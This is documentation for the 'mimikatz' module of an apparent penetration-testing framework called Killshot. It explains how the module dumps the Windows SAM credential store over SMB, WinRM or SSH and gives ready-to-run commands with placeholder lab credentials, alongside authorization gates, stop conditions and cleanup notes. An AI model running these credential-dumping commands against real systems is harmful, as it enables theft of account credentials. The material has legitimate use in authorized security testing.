# mimikatz

> **Status — Built / not independently live-validated:** Credential extraction — SAM dump requires SYSTEM scheduled task

## Synopsis

Credential extraction — SAM dump requires SYSTEM scheduled task

## What it does

`mimikatz` performs a sensitive credential, identity, or configuration operation: Credential extraction — SAM dump requires SYSTEM scheduled task. The `mimikatz` route supports `generate, execute` and binds to mimikatz.

## Why and when to use it

Use it only when the named credential, ticket, policy, or directory objective is in scope and retained output can be protected as sensitive evidence. The page's exact commands keep the `mimikatz` workflow parser-valid and auditable.

## How Killshot runs it

Killshot resolves `mimikatz`, renders its implementation-backed arguments, and uses the authenticated provider named by the command. Generate-only actions create a local artifact; execute actions stage and invoke it or call the native client route. Killshot captures provider output and requires a meaningful module result rather than treating exit code zero alone as success.

## Prerequisites and permissions

Provide credentials accepted by one of the documented protocols and the target rights required for: credential extraction — sam dump requires system scheduled task. Module values are `result_file`, `command`. Execution is gated by `--confirm-sensitive mimikatz`.

## Successful output and artifacts

Success for `mimikatz` means the provider returns evidence consistent with this purpose: credential extraction — sam dump requires system scheduled task. The target capture file `C:\Windows\Temp\killshot-mimikatz.log` is printed by default and then removed. Generated files remain local until execute; captured output and status become sanitized local evidence rather than an invented generic success message.

## Important options and modes

Important modes are the declared `generate, execute` actions. The implementation schema for `mimikatz` exposes `result_file`, `command`; the Module Options table below gives defaults, required values, secret handling, and the exact tool binding `mimikatz`.

## Safety and cleanup

Limit `mimikatz` to authorized targets and inspect its exact command before execution. Killshot removes transient target artifacts it owns; preserve only required sanitized evidence. Mutating, detached, transfer, and sensitive modes still require their module-specific rollback or teardown.

## Usage

See [Examples](#examples) for the complete set of parser-validated literal commands for this built-in module.

## Supported Protocols

smb, winrm, ssh

## Actions

- **Actions:** `generate, execute`
- **Tool binding:** `mimikatz`
- **Safety:** Exact `--confirm-sensitive mimikatz` required for execution.
- **Execution behavior:** Internal target capture file: `C:\Windows\Temp\killshot-mimikatz.log`; its contents are printed by default and the remote file is removed.

## Module Options

| Variable | Requirement | Meaning |
|---|---|---|
| `result_file` | default `C:\Windows\Temp\killshot-mimikatz.log` | Remote Mimikatz log file |
| `command` | default `lsadump::sam exit` | Mimikatz command sequence |

## Enumerate before running

```bash
killshot smb 192.0.2.10 -u labuser -p 'ExamplePassword1!' -M smb-shares execute
killshot smb 192.0.2.10 -u labuser -p 'ExamplePassword1!' -M smb-sessions execute
killshot smb 192.0.2.10 -u labuser -p 'ExamplePassword1!' -M inventory execute
```

Credential profile: establish current user context, token privilege, target process availability, and protection state.

**Positive evidence:** current user context, privilege level, target process or credential store, and authorized collection scope are established. Positive output must identify the intended target and authorized identity, not merely show that port 445 responds.

**Stop conditions:** Do not run without explicit credential-access authorization or when required privilege/process evidence is absent. Also do not run when required privilege or process is absent, protections block safe collection, or credential access is not explicitly authorized.

## Examples

Commands are separated by operator workflow and conditional behavior.

### Generate workflow

```bash
killshot generate -M mimikatz
```

### Execute workflow

```bash
killshot smb 192.0.2.10 -u labuser -p 'ExamplePassword1!' -M mimikatz execute --confirm-sensitive mimikatz
```

## Evidence

- No module-named retained evidence file was found; rely on the status above and validation reports.

## Cleanup

Killshot retains sanitized local evidence and removes transient target artifacts it owns. Detached modules intentionally outlive the launcher and require explicit tunnel/process teardown. Mutating directory, certificate, GPO, or lab-setup modules require their documented inverse/reset operation.
